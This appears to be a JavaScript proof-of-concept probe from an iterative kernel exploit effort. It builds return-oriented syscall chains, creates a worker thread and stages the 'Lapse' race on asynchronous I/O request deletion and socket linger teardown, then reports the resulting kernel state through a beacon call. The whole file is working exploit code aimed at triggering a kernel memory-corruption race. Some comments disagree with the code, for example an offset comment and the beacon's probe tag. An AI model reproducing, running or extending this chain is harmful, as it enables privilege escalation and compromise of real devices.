// probe190 — same as probe189, worker targets the SECOND sub-request (ids[1]).
//
// Adds the Lapse race's worker to the validated Stage 1 setup:
//   round 0: socketpair(release) + listen socket
//   round 1: build worker chain; bind / getsockname / listen
//   round 2: client socket
//   round 3: connect / accept / SO_LINGER
//   round 4: aio_submit(MULTI_READ) / cancel / poll / close(client); thr_new
//   round 5: write(release) / sched_yield / suspend / poll(req_addr) /
//            TCP_INFO / resume
//
// Worker: read(release) -> aio_multi_delete(ids[1], 1, del_errs+4) -> done=1
//         -> thr_exit(0)
//
// Expected: del=0x0 (worker delete succeeded), poll=0x80020003 (ESRCH),
// tcp_state != 4 (the delete dropped the socket ref and the linger RST
// landed), done=0x1, sus=0x0, res=0x0.
const p190_SYS_SOCKET = 0x61;
const p190_SYS_SOCKETPAIR = 0x87;
const p190_SYS_BIND = 0x68;
const p190_SYS_CONNECT = 0x62;
const p190_SYS_ACCEPT = 0x1e;
const p190_SYS_LISTEN = 0x6a;
const p190_SYS_GETSOCKNAME = 0x20;
const p190_SYS_SETSOCKOPT = 0x69;
const p190_SYS_GETSOCKOPT = 0x76;
const p190_SYS_CLOSE = 6;
const p190_SYS_READ = 0x3;
const p190_SYS_WRITE = 0x4;
const p190_SYS_NANOSLEEP = 0xf0;
const p190_SYS_THR_EXIT = 0x1af;
const p190_SYS_SUSPEND = 0x278;
const p190_SYS_RESUME = 0x279;
const p190_SYS_SCHED_YIELD = 0x14b;
const p190_SYS_AIO_SUBMIT = 0x29d;
const p190_SYS_AIO_CANCEL = 0x29a;
const p190_SYS_AIO_POLL = 0x298;
const p190_SYS_AIO_DELETE = 0x296;
const p190_AF_INET = 2;
const p190_AF_UNIX = 1;
const p190_SOCK_STREAM = 1;
const p190_SOL_SOCKET = 0xffff;
const p190_SO_LINGER = 0x80;
const p190_IPPROTO_TCP = 6;
const p190_TCP_INFO = 0x20;
const p190_AIO_MULTI_READ = 0x1001;
const p190_THR_NEW_STUB = 0x1d470;

globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;

let p190_server = 0;
let p190_linger = 0;
let p190_reqs = 0;
let p190_ids = 0;
let p190_errors = 0;
let p190_info = 0;
let p190_info_len = 0;
let p190_addr_len = 0;
let p190_release = 0;
let p190_del_errs = 0;
let p190_poll_err = 0;
let p190_done = 0;
let p190_ctid = 0;
let p190_ptid = 0;
let p190_param = 0;
let p190_tstack = 0;
let p190_tls = 0;
let p190_sus = 0;
let p190_res = 0;
let p190_listen = 0;
let p190_client = 0;
let p190_conn = 0;
let p190_ts20 = 0;
let p190_src = 0;

function p190_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p190_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p190_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return 0;
  return Number(prev[index]);
}

function p190_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p190_tid_call(T, syscall, dst) {
  return [
    T.pop_rdi, p190_ctid,
    T.mov_rax_ptr_rdi, T.mov_rdi_rax,
    T.pop_rax, syscall,
    T.syscall_wrapper,
    T.pop_rdi, dst, T.store_rax,
  ];
}

function poc_prepare() {
  p190_server = malloc(16);
  p190_linger = malloc(8);
  p190_reqs = malloc(0x28 * 3);
  p190_ids = malloc(4 * 3);
  p190_errors = malloc(4 * 3);
  p190_info = malloc(0x100);
  p190_info_len = malloc(4);
  p190_addr_len = malloc(4);
  p190_release = malloc(8);
  p190_del_errs = malloc(8);
  p190_poll_err = malloc(4);
  p190_done = malloc(8);
  p190_ctid = malloc(8);
  p190_ptid = malloc(8);
  p190_param = malloc(0x68);
  p190_tstack = malloc(0x800);
  p190_tls = malloc(0x1000);
  p190_sus = malloc(8);
  p190_res = malloc(8);
  p190_ts20 = malloc(0x10);
  p190_src = malloc(8);

  write8(p190_server, 0);
  write8(p190_server + 1, p190_AF_INET);
  write16(p190_server + 2, 0);
  write32(p190_server + 4, 0x0100007f);
  write32(p190_linger, 1);
  write32(p190_linger + 4, 1);
  for (let i = 0; i < 3; i++) {
    write32(p190_reqs + i * 0x28 + 0x20, 0xffffffff);
    write32(p190_ids + i * 4, 0);
    write32(p190_errors + i * 4, 0);
  }
  for (let i = 0; i < 0x100; i++) write8(p190_info + i, 0);
  write32(p190_info_len, 0x100);
  write32(p190_addr_len, 16);
  write64(p190_release, 0);
  write64(p190_del_errs, 0);
  write32(p190_poll_err, 0);
  write64(p190_done, 0);
  write64(p190_ctid, 0);
  write64(p190_ptid, 0);
  write64(p190_sus, 0);
  write64(p190_res, 0);
  write64(p190_ts20, 0);
  write64(p190_ts20 + 8, 20000000);
  write8(p190_src, 0x41);

  globalThis.PROBE_OUTPUTS = [];
}

function p190_build_worker(T, read_fd) {
  const H = p190_tstack + 0x400;
  let o = H;
  const q = (v) => {
    write64(o, v);
    o += 8;
  };
  const pair = (g, v) => {
    q(g);
    q(v);
  };
  // read(read_fd, info, 1)  (blocks until the main writes)
  pair(T.pop_rax, p190_SYS_READ);
  pair(T.pop_rdi, read_fd);
  pair(T.pop_rsi, p190_info);
  pair(T.pop_rdx, 1);
  q(T.syscall_wrapper);
  // aio_multi_delete(ids+8, 1, del_errs+4)
  pair(T.pop_rax, p190_SYS_AIO_DELETE);
  pair(T.pop_rdi, p190_ids + 4);
  pair(T.pop_rsi, 1);
  pair(T.pop_rdx, p190_del_errs + 4);
  q(T.syscall_wrapper);
  // done = 1
  pair(T.pop_rax, 1);
  pair(T.pop_rdi, p190_done);
  q(T.store_rax);
  // thr_exit(0)
  pair(T.pop_rax, p190_SYS_THR_EXIT);
  pair(T.pop_rdi, 0);
  q(T.syscall_wrapper);

  for (let i = 0; i < 0x68; i++) write8(p190_param + i, 0);
  write64(p190_param + 0x00, T.pop_rax);
  write64(p190_param + 0x08, 0);
  write64(p190_param + 0x10, p190_tstack);
  write64(p190_param + 0x18, 0x400);
  write64(p190_param + 0x20, p190_tls);
  write64(p190_param + 0x28, 0);
  write64(p190_param + 0x30, p190_ctid);
  write64(p190_param + 0x38, p190_ptid);
  write32(p190_param + 0x40, 0);
  write64(p190_param + 0x48, 0);
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;
  const base = native_context.stage.backing;

  if (round === 0) {
    return [
      { rax: p190_SYS_SOCKETPAIR, address: T.syscall_wrapper, args: [p190_AF_UNIX, p190_SOCK_STREAM, 0, p190_release], tag: 'release_pair' },
      { rax: p190_SYS_SOCKET, address: T.syscall_wrapper, args: [p190_AF_INET, p190_SOCK_STREAM, 0], tag: 'listen_sock' },
    ];
  }

  if (round === 1) {
    p190_listen = p190_prev(2);
    const read_fd = stage_view.getUint32(p190_release - base, true);
    p190_build_worker(T, read_fd);
    return [
      { rax: p190_SYS_BIND, address: T.syscall_wrapper, args: [p190_listen, p190_server, 16], tag: 'bind' },
      { rax: p190_SYS_GETSOCKNAME, address: T.syscall_wrapper, args: [p190_listen, p190_server, p190_addr_len], tag: 'getsockname' },
      { rax: p190_SYS_LISTEN, address: T.syscall_wrapper, args: [p190_listen, 1], tag: 'listen' },
    ];
  }

  if (round === 2) {
    return [{ rax: p190_SYS_SOCKET, address: T.syscall_wrapper, args: [p190_AF_INET, p190_SOCK_STREAM, 0], tag: 'client_sock' }];
  }

  if (round === 3) {
    p190_client = p190_prev(1);
    return [
      { rax: p190_SYS_CONNECT, address: T.syscall_wrapper, args: [p190_client, p190_server, 16], tag: 'connect' },
      { rax: p190_SYS_ACCEPT, address: T.syscall_wrapper, args: [p190_listen, 0, 0], tag: 'accept' },
      { rax: p190_SYS_SETSOCKOPT, address: T.syscall_wrapper, args: [p190_client, p190_SOL_SOCKET, p190_SO_LINGER, p190_linger, 8], tag: 'linger' },
    ];
  }

  if (round === 4) {
    p190_conn = p190_prev(2);
    write32(p190_reqs + 2 * 0x28 + 0x20, p190_client);
    return [
      { rax: p190_SYS_AIO_SUBMIT, address: T.syscall_wrapper, args: [p190_AIO_MULTI_READ, p190_reqs, 3, 3, p190_ids], tag: 'aio_submit' },
      { rax: p190_SYS_AIO_CANCEL, address: T.syscall_wrapper, args: [p190_ids, 3, p190_errors], tag: 'aio_cancel' },
      { rax: p190_SYS_AIO_POLL, address: T.syscall_wrapper, args: [p190_ids, 3, p190_errors], tag: 'aio_poll' },
      { rax: p190_SYS_CLOSE, address: T.syscall_wrapper, args: [p190_client], tag: 'close_client' },
      { address: Number(T.errno_fn) - OFFSETS.lk_errno + p190_THR_NEW_STUB, args: [p190_param, 0x68], tag: 'thr_new' },
      { rax: p190_SYS_NANOSLEEP, address: T.syscall_wrapper, args: [p190_ts20, 0], tag: 'warmup20' },
    ];
  }

  const write_fd = stage_view.getUint32(p190_release - base + 4, true);
  write32(p190_info_len, 0x100);
  write32(p190_poll_err, 0);
  return [
    { rax: p190_SYS_WRITE, address: T.syscall_wrapper, args: [write_fd, p190_src, 1], tag: 'release' },
    { rax: p190_SYS_SCHED_YIELD, address: T.syscall_wrapper, args: [], tag: 'yield' },
    { raw: p190_tid_call(T, p190_SYS_SUSPEND, p190_sus), tag: 'suspend' },
    { rax: p190_SYS_AIO_POLL, address: T.syscall_wrapper, args: [p190_ids + 4, 1, p190_poll_err], tag: 'poll_req' },
    { rax: p190_SYS_GETSOCKOPT, address: T.syscall_wrapper, args: [p190_conn, p190_IPPROTO_TCP, p190_TCP_INFO, p190_info, p190_info_len], tag: 'tcp_info' },
    { raw: p190_tid_call(T, p190_SYS_RESUME, p190_res), tag: 'resume' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 6;
}

function poc_finish() {
  beacon(
    'P189',
    `listen=${p190_listen}|client=${p190_client}|conn=${p190_conn}|ids=${p190_u32(p190_ids).toString(16)},${p190_u32(p190_ids + 4).toString(16)},${p190_u32(p190_ids + 8).toString(16)}|errs=${p190_u32(p190_errors).toString(16)},${p190_u32(p190_errors + 4).toString(16)},${p190_u32(p190_errors + 8).toString(16)}|del=0x${p190_u32(p190_del_errs).toString(16)},0x${p190_u32(p190_del_errs + 4).toString(16)}|poll=0x${p190_u32(p190_poll_err).toString(16)}|tcp_state=${p190_u32(p190_info)}|done=0x${p190_u64(p190_done).toString(16)}|sus=0x${p190_u64(p190_sus).toString(16)}|res=0x${p190_u64(p190_res).toString(16)}`,
  );
}
